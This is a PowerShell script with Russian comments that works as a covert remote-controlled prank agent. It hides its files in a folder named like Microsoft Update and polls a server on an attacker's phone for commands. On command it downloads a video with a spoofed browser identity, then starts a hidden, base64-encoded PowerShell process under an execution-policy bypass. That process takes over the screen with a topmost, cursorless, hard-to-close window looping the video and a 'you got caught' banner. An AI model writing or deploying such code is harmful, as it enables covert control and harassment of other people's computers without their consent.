# ====== НАСТРОЙКИ ======
$ServerUrl = "http://192.168.1.50:8080"   # IP телефона:8080
$PollSec   = 2
$UA        = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
# ======================

$workDir    = Join-Path $env:LOCALAPPDATA "Microsoft\MSUpdate"
$pidFile    = Join-Path $workDir "player.pid"
$lastIdFile = Join-Path $workDir "last_id.txt"
$logFile    = Join-Path $workDir "agent.log"
$videoFile  = Join-Path $workDir "video.mp4"

New-Item -ItemType Directory -Path $workDir -Force | Out-Null

function Log($msg) {
    "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss') $msg" | Add-Content $logFile -Encoding UTF8
}

function Stop-Player {
    if (Test-Path $pidFile) {
        $pp = Get-Content $pidFile -ErrorAction SilentlyContinue
        if ($pp) { Stop-Process -Id $pp -Force -ErrorAction SilentlyContinue }
        Remove-Item $pidFile -Force -ErrorAction SilentlyContinue
    }
    Remove-Item $videoFile -Force -ErrorAction SilentlyContinue
}

function Get-Video($url) {
    Remove-Item $videoFile -Force -ErrorAction SilentlyContinue
    try {
        Invoke-WebRequest -Uri $url -OutFile $videoFile -UseBasicParsing `
            -Headers @{ 'User-Agent' = $UA; 'Referer' = 'https://catbox.moe/' } `
            -TimeoutSec 300 -ErrorAction Stop
    } catch {
        Log "IWR failed ($($_.Exception.Message)), trying curl"
        $curl = Join-Path $env:SystemRoot "System32\curl.exe"
        if (Test-Path $curl) {
            & $curl -L -s -A $UA -e "https://catbox.moe/" --max-time 600 -o $videoFile $url
        } else { throw }
    }
    if (-not (Test-Path $videoFile) -or (Get-Item $videoFile).Length -lt 50000) {
        throw "download too small / failed"
    }
    Log "downloaded $((Get-Item $videoFile).Length) bytes"
}

function Start-Player($path) {
    $playerScript = @"
Add-Type -AssemblyName PresentationFramework, PresentationCore, WindowsBase
`$PID | Set-Content '$pidFile'
`$win = New-Object System.Windows.Window
`$win.WindowState='Maximized'; `$win.WindowStyle='None'; `$win.ResizeMode='NoResize'
`$win.Topmost=`$true; `$win.ShowInTaskbar=`$false
`$win.Background=[System.Windows.Media.Brushes]::Black
`$win.Cursor=[System.Windows.Input.Cursors]::None
`$global:me = New-Object System.Windows.Controls.MediaElement
`$global:me.Source = New-Object System.Uri('$path')
`$global:me.LoadedBehavior='Play'
`$global:me.Add_MediaEnded({ `$global:me.Position=[TimeSpan]::Zero; `$global:me.Play() })
`$global:banner = New-Object System.Windows.Controls.TextBlock
`$global:banner.Text='ПОЗДРАВЛЯЮ, ТЫ ПОПАЛСЯ :D'
`$global:banner.FontSize=48; `$global:banner.FontWeight='Bold'
`$global:banner.Foreground=[System.Windows.Media.Brushes]::Red
`$global:banner.HorizontalAlignment='Center'; `$global:banner.VerticalAlignment='Bottom'
`$global:banner.Margin='0,0,0,80'
`$grid = New-Object System.Windows.Controls.Grid
`$grid.Children.Add(`$global:me)|Out-Null; `$grid.Children.Add(`$global:banner)|Out-Null
`$win.Content=`$grid
`$global:t = New-Object System.Windows.Threading.DispatcherTimer
`$global:t.Interval=[TimeSpan]::FromMilliseconds(400)
`$global:t.Add_Tick({ `$global:banner.Opacity = 1 - `$global:banner.Opacity })
`$global:t.Start()
`$win.Add_PreviewKeyDown({ param(`$s,`$e)
    if (`$e.Key -eq 'Q' -and [System.Windows.Input.Keyboard]::Modifiers -band 3) { `$win.Close() } })
`$app = New-Object System.Windows.Application
`$app.Run(`$win)
"@
    $enc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($playerScript))
    Start-Process powershell -ArgumentList "-NoProfile -ExecutionPolicy Bypass -EncodedCommand $enc" -WindowStyle Hidden | Out-Null
    Start-Sleep -Milliseconds 800
    Log "player started"
}

# ---- стартовое состояние ----
$lastId = 0
if (Test-Path $lastIdFile) { [void][int]::TryParse((Get-Content $lastIdFile), [ref]$lastId) }
Log "agent started, server=$ServerUrl, lastId=$lastId"

# ---- основной цикл ----
$fail = 0
while ($true) {
    try {
        $st = Invoke-RestMethod -Uri "$ServerUrl/state" -TimeoutSec 5 -UseBasicParsing
        if ($fail -gt 0) { Log "server back"; $fail = 0 }

        if ($st.id -gt $lastId) {
            $lastId = $st.id
            $lastId | Set-Content $lastIdFile -Force
            Log "command #$($st.id) $($st.action)"

            Stop-Player
            if ($st.action -eq 'play' -and $st.url) {
                Get-Video $st.url
                Start-Player $videoFile
            }
        }
    } catch {
        if ($fail -eq 0) { Log "poll failed: $($_.Exception.Message)" }
        $fail++
        if ($fail -ge 15) { $fail = 0 }      # чтобы лог не разрастался
    }
    Start-Sleep -Seconds $PollSec
}
